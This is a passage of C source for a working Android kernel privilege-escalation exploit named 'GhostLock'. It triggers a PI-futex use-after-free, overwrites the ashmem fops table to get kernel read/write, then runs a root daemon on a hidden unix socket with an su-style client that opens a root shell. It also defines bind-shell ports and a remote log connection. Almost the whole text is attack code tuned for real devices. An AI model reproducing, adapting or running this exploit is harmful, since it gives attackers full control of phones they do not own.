#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <arpa/inet.h>
#include <poll.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stddef.h>
#include <stdatomic.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <dirent.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/select.h>
#include <sys/eventfd.h>
#include <sys/wait.h>
#include <termios.h>
#include <time.h>
#include <unistd.h>

#include "gl_profile.h"

static struct gl_profile g_profile;

#define INIT_TASK (g_profile.init_task)
#define PI_TASK (g_profile.pi_task)
#define INIT_TASK_TASKS (INIT_TASK + g_profile.task_tasks_off)
#define TASK_TASKS_OFF (g_profile.task_tasks_off)
#define TASK_REAL_CRED_OFF (g_profile.task_real_cred_off)
#define TASK_CRED_OFF (g_profile.task_cred_off)
#define TASK_COMM_OFF (g_profile.task_comm_off)
#define ASHMEM_MISC_FOPS (g_profile.ashmem_misc_fops)
#define ASHMEM_FOPS (g_profile.ashmem_fops)
#define CONFIGFS_READ_FILE (g_profile.configfs_read_file)
#define CONFIGFS_WRITE_FILE (g_profile.configfs_write_file)
#define ASHMEM_NAME_LEN 256
#define ASHMEM_NAME_PREFIX_LEN 11u
#define __ASHMEMIOC 0x77
#define ASHMEM_SET_NAME _IOW(__ASHMEMIOC, 1, char[ASHMEM_NAME_LEN])
#define ASHMEM_GET_SIZE _IO(__ASHMEMIOC, 4)
#define PAYLOAD_LEN 0x120
#define WAITER_CORE (g_profile.waiter_core)
#define CONSUMER_CORE (g_profile.consumer_core)
#define CONSUMER_DELAY_US (g_profile.consumer_delay_us)
#define ROOT_SOCK_NAME "ghostlock_root"
#define BIND_SHELL_PORT 9999
#define LM_SHELL_PORT 9060

/* Reboot-surviving diagnostic log: appended + fsync'd to a real file so it
 * survives the adb stream loss and the kernel reboots. */
static int g_dlog_fd = -1;
static int g_fast;   /* GL_FAST: shrink the window between hit and root */
/* GL_HOT_OPEN: after the hijack an fsync of the diag file can stall for ~1 s
 * (writeback is wedged), which is most of the box's remaining life. Buffer
 * lines in page cache instead and flush once root is reached. */
static int g_no_sync;
static int g_netlog_fd = -1;
/* Set as soon as a hit is confirmed. Post-hit file I/O (diag write, stderr
 * redirect to the run log) goes through the filesystem writeback path, which
 * is wedged after the reclaim hijack and triggers direct reclaim/SLUB stalls
 * (~11 s WDT reset). netlog() (non-blocking socket send) is the only safe
 * post-hit log. g_null_fd is pre-opened so silencing costs no allocation. */
static volatile int g_hot;
static int g_null_fd = -1;
/* GL_KRW_TRACE: netlog a checkpoint on each KRW sub-step (set_name/pread) to
 * bisect a post-hit stall without touching the filesystem. */
static int g_krw_trace;
static void netlog_init(void) {
    const char *ep = getenv("GL_NETLOG");
    if (!ep)
        return;
    const char *colon = strrchr(ep, ':');
    if (!colon)
        return;
    char host[64];
    size_t hl = (size_t)(colon - ep);
    if (hl == 0 || hl >= sizeof(host))
        return;
    memcpy(host, ep, hl);
    host[hl] = '\0';
    int port = atoi(colon + 1);
    if (port <= 0 || port > 65535)
        return;
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons((uint16_t)port);
    sa.sin_addr.s_addr = inet_addr(host);
    int fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return;
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        close(fd);
        return;
    }
    int one = 1;
    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one));
    g_netlog_fd = fd;
}
static void netlog(const char *fmt, ...) {
    if (g_netlog_fd < 0)
        return;
    char b[256];
    int n = 0;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    n += snprintf(b + n, sizeof(b) - n, "[%ld.%03ld] ", (long)ts.tv_sec,
                  (long)(ts.tv_nsec / 1000000L));
    va_list ap;
    va_start(ap, fmt);
    n += vsnprintf(b + n, sizeof(b) - n, fmt, ap);
    va_end(ap);
    if (n > (int)sizeof(b) - 2)
        n = (int)sizeof(b) - 2;
    b[n++] = '\n';
    (void)send(g_netlog_fd, b, (size_t)n, MSG_DONTWAIT | MSG_NOSIGNAL);
}
static void dlog(const char *fmt, ...) {
    /* Post-hit: never touch the filesystem (writeback is wedged -> WDT). */
    if (g_hot || getenv("GL_NO_DLOG_HOT"))
        return;
    const char *path = getenv("GL_DIAG_FILE");
    if (!path)
        path = "/data/local/tmp/gl/diag.txt";
    if (g_dlog_fd < 0) {
        g_dlog_fd = open(path, O_WRONLY | O_CREAT | O_APPEND, 0644);
        if (g_dlog_fd < 0)
            return;
    }
    char buf[320];
    int n = 0;
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    n += snprintf(buf + n, sizeof(buf) - n, "[%ld.%03ld] ", (long)ts.tv_sec,
                  (long)(ts.tv_nsec / 1000000L));
    va_list ap;
    va_start(ap, fmt);
    n += vsnprintf(buf + n, sizeof(buf) - n, fmt, ap);
    va_end(ap);
    if (n > (int)sizeof(buf) - 2)
        n = (int)sizeof(buf) - 2;
    buf[n++] = '\n';
    ssize_t w = write(g_dlog_fd, buf, (size_t)n);
    (void)w;
    if (g_no_sync)
        return; /* hot path: keep it in page cache, no fsync stall */
    /* fsync survives a hard reset but costs milliseconds. In fast mode only the
     * milestone lines are forced to disk. */
    if (!g_fast || strstr(buf, "hit=") || strstr(buf, "hit-") || strstr(buf, "opened") ||
        strstr(buf, "krw") || strstr(buf, "root") || strstr(buf, "HOLD") ||
        strstr(buf, "blob") || strstr(buf, "CMP"))
        fsync(g_dlog_fd);
}

/* Call once a hit is confirmed, before any post-hit syscall: kill diag-file
 * writes and point stderr at /dev/null. Both are pre-set up (fd 2 dup2 and a
 * pre-opened /dev/null) so this call itself allocates nothing. */
static void hot_silence_stdio(void) {
    g_hot = 1;
    int rc = -1;
    if (g_null_fd >= 0)
        rc = dup2(g_null_fd, 2);
    /* If dup2 failed, close fd 2 so dprintf(2,...) returns EBADF (no file
     * write, no allocation) instead of hitting the wedged run-log file. */
    if (rc < 0)
        close(2);
    netlog("m hot-silenced nullfd=%d dup2=%d", g_null_fd, rc);
}

/* A crash in any thread kills the whole process and would otherwise leave no
 * trace: the diag just stops. Log the signal from an alternate stack so a
 * corrupted thread stack cannot prevent the report. */
static void crash_handler(int sig) {
    char m[48];
    int n = 0;
    const char *p = "[sig] caught ";
    while (*p)
        m[n++] = *p++;
    if (sig >= 10)
        m[n++] = (char)('0' + (sig / 10) % 10);
    m[n++] = (char)('0' + sig % 10);
    m[n++] = '\n';
    if (g_dlog_fd >= 0) {
        write(g_dlog_fd, m, (size_t)n);
        fsync(g_dlog_fd);
    }
    netlog("[sig] caught %d", sig);
    _exit(70);
}

static void crash_stack(void) {
    size_t sz = 64 * 1024;
    void *p = mmap(NULL, sz, PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (p == MAP_FAILED)
        return;
    stack_t ss;
    ss.ss_sp = p;
    ss.ss_size = sz;
    ss.ss_flags = 0;
    sigaltstack(&ss, NULL);
}

static void install_crash_handlers(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = crash_handler;
    sa.sa_flags = SA_ONSTACK | SA_RESTART;
    sigemptyset(&sa.sa_mask);
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGILL, &sa, NULL);
    sigaction(SIGABRT, &sa, NULL);
    sigaction(SIGFPE, &sa, NULL);
}

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif
#define GROUP_SOURCE_REQ_LEN 0x104

static uint32_t f_wait, f_pi_target, f_pi_chain;
static atomic_int waiter_tid, waiter_ready, waiter_waiting, owner_started;
static atomic_int consumer_go, consumer_done, consumer_launch, consumer_fired;
/* GL_WAITER_REPAIR: a normal PI futex owned by main, used to overwrite the
 * waiter's dangling pi_blocked_on with a real, live rt_mutex_waiter after the
 * hit.  task_blocks_on_rt_mutex() assigns it unconditionally (rtmutex.c:964),
 * which is the repair; the waiter then stays blocked on this lock forever. */
static uint32_t f_repair;
static atomic_int g_repair_go;
static int g_waiter_repair;
static atomic_int g_consumer_tid, g_owner_tid;
static uint8_t payload[PAYLOAD_LEN];
static uint32_t g_write_target;
static uint32_t g_write_value;
static unsigned g_selfproof_off;
static int g_write_reverse;
static int g_direct_write;
static int stamp_sock = -1;
static const char *g_ashmem_path;
/* Hot open: the consumer thread performs the rb_erase write inside its own
 * set_nice() syscall, so it can open and probe the hijacked ashmem node in the
 * same slice, on the same core, without a wakeup or a migration. */
static int g_hot_open;
static volatile int g_consumer_fd = -1;
static volatile int g_consumer_probed;
static volatile int g_consumer_ok;
static volatile uint32_t g_consumer_check;
/* Coarse post-hit stage, polled by the heartbeat thread. Tells us exactly
 * which step a wedged consumer was inside even when its netlog() lines are
 * lost: 1 set_nice, 2 opened, 4x blob install, 5x configfs write, 6x read. */
static volatile int g_hot_stage;
/* Fine-grained KRW progress, polled by the heartbeat (hb k=).  Independent of
 * netlog: 1..8 = kernel_write_data steps, 1000/i = SET_NAME i in flight in
 * set_ashmem_blob, 2000+i = zeroing SET_NAME pos i done, 3000+i = ... */
static volatile int g_krw_step;
/* Which CPU the 100 ms heartbeat parks on.  Must differ from main's core
 * (GL_MAIN_CORE) so a main stuck with preemption disabled cannot starve it. */
static int g_hb_core = 1;
/* Index of the SET_NAME currently in flight inside set_ashmem_blob().  Printed
 * by the heartbeat so a dead hit still shows how far the blob got without
 * spending a single extra syscall. */
static volatile int g_blob_step;
/* Post-hit diagnostic hold: sit in netlog+usleep only for N us with
 * g_krw_step=<k>, so the heartbeat shows exactly which step we are inside
 * even when that step's own return line is lost to a freeze. Used to split
 * "GET_SIZE never returned" from "GET_SIZE returned, SET_NAME killed us". */
static void step_hold(const char *env, int k, const char *tag) {
    static const char *held[8];
    const char *v = getenv(env);
    if (!v || !*v)
        return;
    unsigned long us = strtoul(v, NULL, 0);
    if (!us)
        return;
    /* One-shot per env var: the first `hold start` line is the proof we need;
     * later calls must not slow the KRW if this hit is a survivor. */
    for (unsigned i = 0; i < 8; i++)
        if (held[i] == env)
            return;
    for (unsigned i = 0; i < 8; i++) {
        if (!held[i]) {
            held[i] = env;
            break;
        }
    }
    g_krw_step = k;
    netlog("m %s hold start us=%lu", tag, us);
    while (us) {
        useconds_t chunk = us > 500000ul ? 500000u : (useconds_t)us;
        usleep(chunk);
        us -= chunk;
        netlog("m %s hold left=%lu", tag, us);
    }
    netlog("m %s hold done", tag);
}
static uint32_t g_fake_fops;
/* Set once we have repointed ashmem_misc.fops back at the real table. Our own
 * fd cached f_op at open() time, so it keeps the fake table, but every fresh
 * open() by another process must see the real table. After the restore the
 * blob's +0x0b byte (top byte of the global fops field) must be the REAL top
 * byte, or each later SET_NAME would re-corrupt the restored pointer. */
static volatile int g_global_fops_restored;
static int kernel_read_u32(int fd, uint32_t target, uint32_t *value);
static ssize_t kernel_write_data(int fd, uint32_t target, const void *data, size_t len);
/* Design-B early restore: put the real ashmem_fops back as soon as our hot fd
 * has captured the fake table.  Unlike the design-A pair write, this preserves
 * misc_list.next (writing misc_list there would orphan every misc device that
 * sits after ashmem in the list).  kernel_write_data() NULs target[len], so
 * read list.next first and write it back verbatim; the NUL then lands on
 * list.prev (+0x10), which misc_open's forward walk never reads. */
static int restore_global_fops_only(int fd) {
    uint32_t next = 0;
    if (!kernel_read_u32(fd, ASHMEM_MISC_FOPS + 4, &next))
        return 0;
    uint32_t pair[2] = { ASHMEM_FOPS, next };
    if (kernel_write_data(fd, ASHMEM_MISC_FOPS, pair, sizeof(pair)) != (ssize_t)sizeof(pair))
        return 0;
    g_global_fops_restored = 1;
    return 1;
}
static int root_listener = -1;
static char **g_argv;
static int g_tries = 1;
/* Set once the rb_erase write actually landed on a reclaim page. After that
 * point ashmem_misc.fops points into our socket page, so we must keep the page
 * (and this process) alive instead of execv/_exit. */
static int g_hit_ok;
static const char *g_exec_script = NULL;
/* GL_NO_HOT_PIN: main is already pinned to cpu0 at startup (pin_core(0) before
 * the trigger), so the post-hit pin_core(0) at the open stage is redundant - but
 * its sched_setaffinity takes rq->lock, which hangs on a runqueue poisoned by
 * the rtmutex UAF (probe56: 6/6 hits died between `m hot-silenced` and
 * `m hot pinned`). Skip the redundant syscall post-hit. */
static int g_no_hot_pin;

struct local_sched_attr {
    uint32_t size, policy;
    uint64_t flags;
    int32_t nice;
    uint32_t priority;
    uint64_t runtime, deadline, period;
};

static void pin_core(unsigned core) {
    cpu_set_t set;
    CPU_ZERO(&set);
    CPU_SET(core, &set);
    syscall(__NR_sched_setaffinity, 0, sizeof(set), &set);
}

static long set_nice(int tid, int nice) {
    struct local_sched_attr a;
    memset(&a, 0, sizeof(a));
    a.size = sizeof(a);
    a.policy = SCHED_BATCH;
    a.nice = nice;
    return syscall(__NR_sched_setattr, tid, &a, 0);
}

static void put_a32(unsigned off, uint32_t value) {
    *(uint32_t *)(payload + off) = value;
}

static int prepare_stack_stamp(void) {
    int type, proto;
    switch (g_profile.stamp_socket_kind) {
    case 1:
        type = SOCK_STREAM;
        proto = 0;
        break;
    case 2:
        type = SOCK_RAW;
        proto = IPPROTO_RAW;
        break;
    default:
        type = SOCK_DGRAM;
        proto = 0;
        break;
    }
    stamp_sock = socket(AF_INET6, type, proto);
    if (stamp_sock < 0)
        return 0;
    dprintf(2, "[stamp] socket kind=%u fd=%d copy_depth=%#x waiter_depth=%#x delta=%d\n",
            g_profile.stamp_socket_kind, stamp_sock, g_profile.stamp_copy_depth,
            g_profile.stamp_waiter_depth,
            (int)((int)g_profile.stamp_waiter_depth - (int)g_profile.stamp_copy_depth));
    return 1;
}

static void stamp_stack(void) {
    uint8_t buf[GROUP_SOURCE_REQ_LEN];
    memset(buf, 0, sizeof(buf));

    int delta = (int)g_profile.stamp_waiter_depth - (int)g_profile.stamp_copy_depth;
    unsigned covered = 0;
    for (int k = 0; k < (int)sizeof(buf); k++) {
        int j = k + delta;
        if (j >= 0 && j < 0x24) {
            buf[k] = payload[j];
            covered++;
        }
    }
    dprintf(2, "[stamp] copy armed delta=%d covered=%u (%s)\n", delta, covered,
            delta > 0 ? "tree_entry out of reach" : "full waiter image");
    atomic_store(&consumer_go, 1);
    while (!atomic_load(&consumer_launch))
        __asm__ volatile("yield" ::: "memory");
    for (;;) {
        if (g_waiter_repair && atomic_load(&g_repair_go)) {
            /* The trigger's chain walk is over (main only sets this after the
             * marker).  Blocking on a real PI futex makes the kernel write a
             * fresh rt_mutex_waiter into W->pi_blocked_on, replacing the
             * dangling pointer into this (now reused) kernel stack.  Main owns
             * f_repair and never unlocks, so this syscall does not return. */
            dlog("waiter repair: LOCK_PI(f_repair)");
            netlog("w repair enter tid=%d", (int)syscall(__NR_gettid));
            errno = 0;
            long rr = syscall(__NR_futex, &f_repair, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
            netlog("w repair ret=%ld errno=%d", rr, errno);
            for (;;)
                sleep(60);
        }
        setsockopt(stamp_sock, IPPROTO_IPV6, MCAST_JOIN_SOURCE_GROUP, buf, sizeof(buf));
    }
}

static void *waiter_fn(void *unused) {
    (void)unused;
    crash_stack();
    pin_core(WAITER_CORE);
    int tid = (int)syscall(__NR_gettid);
    atomic_store(&waiter_tid, tid);
    if (syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        dprintf(2, "[w] LOCK_PI(chain) errno=%d\n", errno);
        return NULL;
    }
    atomic_store(&waiter_ready, 1);
    while (!atomic_load(&owner_started))
        usleep(1000);
    struct timespec timeout;
    syscall(__NR_clock_gettime, CLOCK_MONOTONIC, &timeout);
    timeout.tv_sec += 5;
    atomic_store(&waiter_waiting, 1);
    dprintf(2, "[w] WAIT_REQUEUE_PI\n");
    syscall(__NR_futex, &f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &timeout, &f_pi_target, 0);
    dlog("waiter futex returned errno=%d", errno);
    dprintf(2, "[w] returned errno=%d; stamping\n", errno);
    syscall(__NR_futex, &f_pi_chain, FUTEX_UNLOCK_PI, 0, NULL, NULL, 0);
    stamp_stack();
    return NULL;
}

static void *owner_fn(void *unused) {
    (void)unused;
    crash_stack();
    /* GL_OWNER_CORE: keep the task that the PI chain boosts on a known core.
     * The fake task's task_cpu is 0, so rt_mutex_setprio() locks cpu0's rq;
     * pinning the real owner there too concentrates any rq corruption on cpu0
     * instead of letting it follow main. */
    const char *oc = getenv("GL_OWNER_CORE");
    if (oc && *oc)
        pin_core((unsigned)strtoul(oc, NULL, 0));
    atomic_store(&g_owner_tid, (int)syscall(__NR_gettid));
    if (syscall(__NR_futex, &f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0)) {
        dprintf(2, "[o] LOCK_PI(target) errno=%d\n", errno);
        return NULL;
    }
    while (!atomic_load(&waiter_ready))
        usleep(1000);
    atomic_store(&owner_started, 1);
    dprintf(2, "[o] LOCK_PI(chain)\n");
    syscall(__NR_futex, &f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    for (;;)
        sleep(60);
}

static int g_hb_ms;

/* Independent heartbeat: if these stop while a caller is stuck, the whole box
 * is locked (IRQs off); if they continue, only that syscall is blocked. */
static void *hb_fn(void *unused) {
    (void)unused;
    pin_core(g_hb_core);
    for (unsigned i = 0;; i++) {
        usleep((useconds_t)g_hb_ms * 1000u);
        netlog("hb %u cpu=%d st=%d bs=%d k=%d", i, sched_getcpu(), g_hot_stage,
               g_blob_step, g_krw_step);
    }
    return NULL;
}

static void *consumer_fn(void *unused) {
    (void)unused;
    crash_stack();
    pin_core(CONSUMER_CORE);
    atomic_store(&g_consumer_tid, (int)syscall(__NR_gettid));
    int tid;
    while (!(tid = atomic_load(&waiter_tid)))
        usleep(1000);
    while (!atomic_load(&consumer_go)) {
    }
    dprintf(2, "[c] sched_setattr trigger tid=%d handshake=1\n", tid);
    errno = 0;
    atomic_store(&consumer_launch, 1);
    usleep(CONSUMER_DELAY_US);
    g_hot_stage = 1;
    long ret = set_nice(tid, 19);
    atomic_store(&consumer_fired, 1);
    g_hot_stage = 2;
    netlog("c set_nice ret=%ld errno=%d", ret, errno);
    if (g_hot_open) {
        /* Silence stdio for BOTH hot sub-modes: the consumer's post-block
         * dlog/dprintf would otherwise write the run-log file post-hit (a
         * known filesystem/alloc hazard) and contaminate the no-op control. */
        hot_silence_stdio();
        g_hot_stage = 3;
    }
    if (g_hot_open && getenv("GL_HOT_NOOP")) {
        /* Control: run the trigger exactly like the hot path but issue ZERO
         * post-hit syscalls on the hijacked fd (no open/ioctl/blob). Main
         * classifies the erase with the safe MSG_PEEK marker scan and idles.
         * Separates "trigger tail kills the box" from "a post-hit fd syscall
         * kills it" (dup2-to-/dev/null is the only post-hit syscall). */
        netlog("c hot noop (no post-hit fd syscalls)");
        g_consumer_probed = 1;
    } else if (g_hot_open) {
        int fd = open(g_ashmem_path, O_RDWR | O_CLOEXEC | O_LARGEFILE);
        int oerr = fd < 0 ? errno : 0;
        g_consumer_fd = fd;
        g_hot_stage = 4;
        netlog("c hot open fd=%d errno=%d cpu=%d", fd, oerr, sched_getcpu());
        if (fd >= 0) {
            if (getenv("GL_RESTORE_FIRST")) {
                /* Close the global landmine at once: our fd captured the fake
                 * f_op at open() time, so repoint ashmem_misc.fops (and
                 * list.next) back at the real table now, before any other
                 * process opens /dev/ashmem and treats &ashmem_misc as an
                 * asma. Written 8 bytes so the target+len NUL lands on
                 * list.prev (+0x10), which the next SET_NAME refills. */
                uint32_t pair[2] = { ASHMEM_FOPS, 0xc1179968u /* dmisc_list */ };
                errno = 0;
                g_hot_stage = 45;
                ssize_t rr = kernel_write_data(fd, ASHMEM_MISC_FOPS, pair, sizeof(pair));
                g_hot_stage = 46;
                netlog("c hot fops-restore ret=%zd errno=%d", rr, errno);
                g_global_fops_restored = 1;
            }
            if (getenv("GL_HOT_DIAG")) {
                /* Bisect the first-SET_NAME wedge without installing a blob:
                 * GET_SIZE (0x7704) is a plain load (no ashmem_mutex);
                 * GET_NAME (0x81007702) takes the same ashmem_mutex as
                 * set_name but only reads asma+0x0b. If GET_SIZE returns but
                 * GET_NAME hangs, the mutex is the killer; if both return,
                 * the wedge is inside set_name's user copy/strcpy. */
                errno = 0;
                g_hot_stage = 30;
                long gs = ioctl(fd, 0x7704, 0);
                netlog("c hot gsz ret=%ld errno=%d", gs, errno);
                static char gname[256];
                memset(gname, 0, sizeof(gname));
                errno = 0;
                g_hot_stage = 31;
                long gn = ioctl(fd, 0x81007702, gname);
                netlog("c hot gname ret=%ld errno=%d b0=%02x b1=%02x",
                       gn, errno, (unsigned char)gname[0],
                       (unsigned char)gname[1]);
                g_hot_stage = 32;
            }
            if (!getenv("GL_NO_LRU_PREZERO")) {
                /* The WRITE blob keeps ashmem_shrinker.scan_objects valid, so
                 * zeroing lru_count is safe even with the hijack live. This
                 * MUST precede the first READ blob (which clears +0x2c), or
                 * do_shrink_slab() calls a NULL scan_objects and hard-locks. */
                uint32_t lru_zero = 0;
                errno = 0;
                ssize_t lz = kernel_write_data(fd, 0xc125a468u, &lru_zero,
                                               sizeof(lru_zero));
                netlog("c hot prezero ret=%zd errno=%d", lz, errno);
            }
            uint32_t v = 0;
            errno = 0;
            g_hot_stage = 8;
            int ok = kernel_read_u32(fd, g_fake_fops + g_profile.fops_read_off, &v);
            g_hot_stage = 9;
            g_consumer_check = v;
            if (ok && v == CONFIGFS_READ_FILE) {
                g_hit_ok = 1;
                if (getenv("GL_RESTORE_FOPS_ONLY")) {
                    errno = 0;
                    g_hot_stage = 47;
                    int rf = restore_global_fops_only(fd);
                    g_hot_stage = 48;
                    netlog("c hot fops-only ret=%d errno=%d", rf, errno);
                }
                g_consumer_ok = 1;
            }
            netlog("c hot probe ok=%d v=%08x errno=%d", g_consumer_ok, v, errno);
        }
        g_consumer_probed = 1;
    }
    /* GL_CONSUMER_TAIL_US: post-trigger delay before consumer_done. Every
     * historical hit had scan_done-set_nice floored at 61-63 ms, exactly this
     * 60 ms sleep, so test whether the erase marker is really gated on the
     * consumer still being alive/asleep. 0 moves the tail onto the trigger. */
    unsigned tail_us = 60000;
    const char *tail_env = getenv("GL_CONSUMER_TAIL_US");
    if (tail_env && *tail_env)
        tail_us = (unsigned)strtoul(tail_env, NULL, 0);
    netlog("c tail enter us=%u", tail_us);
    usleep(tail_us);
    dlog("consumer set_nice ret=%ld errno=%d (post-trigger)", ret, errno);
    dprintf(2, "[c] sched_setattr ret=%ld errno=%d\n", ret, errno);
    atomic_store(&consumer_done, 1);
    return NULL;
}

#define GL_SHELL_MAGIC "\x01GLSHELL"
#define GL_SHELL_MAGIC_LEN 8

static int root_connect(void) {
    int fd = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (fd < 0 || connect(fd, (struct sockaddr *)&sa, salen) < 0) {
        if (fd >= 0)
            close(fd);
        return -1;
    }
    return fd;
}

static int send_with_fds(int sock, const void *data, size_t len, const int *fds, int nfds) {
    struct msghdr msg;
    struct iovec iov;
    char control[CMSG_SPACE(sizeof(int) * 3)];
    memset(&msg, 0, sizeof(msg));
    memset(control, 0, sizeof(control));
    iov.iov_base = (void *)data;
    iov.iov_len = len;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    if (nfds > 0) {
        msg.msg_control = control;
        msg.msg_controllen = CMSG_SPACE(sizeof(int) * nfds);
        struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg);
        cmsg->cmsg_level = SOL_SOCKET;
        cmsg->cmsg_type = SCM_RIGHTS;
        cmsg->cmsg_len = CMSG_LEN(sizeof(int) * nfds);
        memcpy(CMSG_DATA(cmsg), fds, sizeof(int) * nfds);
    }
    return sendmsg(sock, &msg, 0) >= 0;
}

static ssize_t recv_with_fds(int sock, void *data, size_t len, int *fds, int *nfds) {
    struct msghdr msg;
    struct iovec iov;
    char control[CMSG_SPACE(sizeof(int) * 3)];
    memset(&msg, 0, sizeof(msg));
    iov.iov_base = data;
    iov.iov_len = len;
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);
    *nfds = 0;
    ssize_t n = recvmsg(sock, &msg, 0);
    if (n < 0)
        return n;
    for (struct cmsghdr *cmsg = CMSG_FIRSTHDR(&msg); cmsg; cmsg = CMSG_NXTHDR(&msg, cmsg)) {
        if (cmsg->cmsg_level == SOL_SOCKET && cmsg->cmsg_type == SCM_RIGHTS) {
            int count = (cmsg->cmsg_len - CMSG_LEN(0)) / sizeof(int);
            if (count > 3)
                count = 3;
            memcpy(fds, CMSG_DATA(cmsg), sizeof(int) * count);
            *nfds = count;
        }
    }
    return n;
}

static int root_client(int argc, char **argv) {
    int fd = root_connect();
    if (fd < 0) {
        dprintf(2, "connect @%s failed: %s\n", ROOT_SOCK_NAME, strerror(errno));
        return 1;
    }
    for (int i = 2; i < argc; i++) {
        if (i != 2)
            write(fd, " ", 1);
        write(fd, argv[i], strlen(argv[i]));
    }
    write(fd, "\n", 1);
    shutdown(fd, SHUT_WR);
    char buf[4096];
    ssize_t n;
    while ((n = read(fd, buf, sizeof(buf))) > 0)
        write(1, buf, (size_t)n);
    close(fd);
    return 0;
}

static int su_main(int argc, char **argv) {
    const char *cmd = NULL;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "-c") && i + 1 < argc) {
            cmd = argv[i + 1];
            break;
        }
        if (!strcmp(argv[i], "-") || !strcmp(argv[i], "-l") || !strcmp(argv[i], "root") ||
            !strcmp(argv[i], "0") || !strcmp(argv[i], "--login"))
            continue;
        if (argv[i][0] != '-') {
            cmd = argv[i];
            break;
        }
    }
    int fd = root_connect();
    if (fd < 0) {
        dprintf(2, "su: GhostLock root daemon not running\n");
        return 1;
    }
    if (cmd) {
        write(fd, cmd, strlen(cmd));
        write(fd, "\n", 1);
        shutdown(fd, SHUT_WR);
        char buf[4096];
        ssize_t n;
        while ((n = read(fd, buf, sizeof(buf))) > 0)
            write(1, buf, (size_t)n);
        close(fd);
        return 0;
    }

    char req[GL_SHELL_MAGIC_LEN + 4096];
    memcpy(req, GL_SHELL_MAGIC, GL_SHELL_MAGIC_LEN);
    size_t reqlen = GL_SHELL_MAGIC_LEN;
    if (getcwd(req + reqlen, sizeof(req) - reqlen))
        reqlen += strlen(req + reqlen);

    int master = posix_openpt(O_RDWR | O_NOCTTY);
    int slave = -1;
    if (master >= 0 && grantpt(master) == 0 && unlockpt(master) == 0) {
        char *sn = ptsname(master);
        if (sn)
            slave = open(sn, O_RDWR | O_NOCTTY);
    }
    if (slave < 0) {
        if (master >= 0)
            close(master);
        int fds[3] = {0, 1, 2};
        if (!send_with_fds(fd, req, reqlen, fds, 3)) {
            dprintf(2, "su: shell request failed: %s\n", strerror(errno));
            close(fd);
            return 1;
        }
        char b;
        while (read(fd, &b, 1) > 0) {
        }
        close(fd);
        return 0;
    }

    struct winsize ws;
    if (ioctl(0, TIOCGWINSZ, &ws) == 0)
        ioctl(slave, TIOCSWINSZ, &ws);
    struct termios oldt;
    int raw = 0;
    if (tcgetattr(0, &oldt) == 0) {
        struct termios rawt = oldt;
        cfmakeraw(&rawt);
        raw = tcsetattr(0, TCSANOW, &rawt) == 0;
    }

    int sfds[3] = {slave, slave, slave};
    if (!send_with_fds(fd, req, reqlen, sfds, 3)) {
        dprintf(2, "su: shell request failed: %s\n", strerror(errno));
        if (raw)
            tcsetattr(0, TCSANOW, &oldt);
        close(slave);
        close(master);
        close(fd);
        return 1;
    }
    close(slave);

    for (;;) {
        fd_set rf;
        FD_ZERO(&rf);
        FD_SET(0, &rf);
        FD_SET(master, &rf);
        FD_SET(fd, &rf);
        int mx = master > fd ? master : fd;
        if (select(mx + 1, &rf, NULL, NULL, NULL) < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        char buf[4096];
        ssize_t n;
        if (FD_ISSET(0, &rf)) {
            n = read(0, buf, sizeof(buf));
            if (n <= 0 || write(master, buf, (size_t)n) < 0)
                break;
        }
        if (FD_ISSET(master, &rf)) {
            n = read(master, buf, sizeof(buf));
            if (n <= 0)
                break;
            write(1, buf, (size_t)n);
        }
        if (FD_ISSET(fd, &rf)) {
            n = read(fd, buf, sizeof(buf));
            if (n <= 0)
                break;
        }
    }

    if (raw)
        tcsetattr(0, TCSANOW, &oldt);
    close(master);
    close(fd);
    return 0;
}

static int prepare_root_listener(void) {
    int s = socket(AF_UNIX, SOCK_STREAM, 0);
    struct sockaddr_un sa;
    memset(&sa, 0, sizeof(sa));
    sa.sun_family = AF_UNIX;
    memcpy(sa.sun_path + 1, ROOT_SOCK_NAME, sizeof(ROOT_SOCK_NAME) - 1);
    socklen_t salen =
        (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + sizeof(ROOT_SOCK_NAME) - 1);
    if (s < 0 || bind(s, (struct sockaddr *)&sa, salen) < 0 || listen(s, 4) < 0) {
        dprintf(2, "[-] root listener setup failed errno=%d\n", errno);
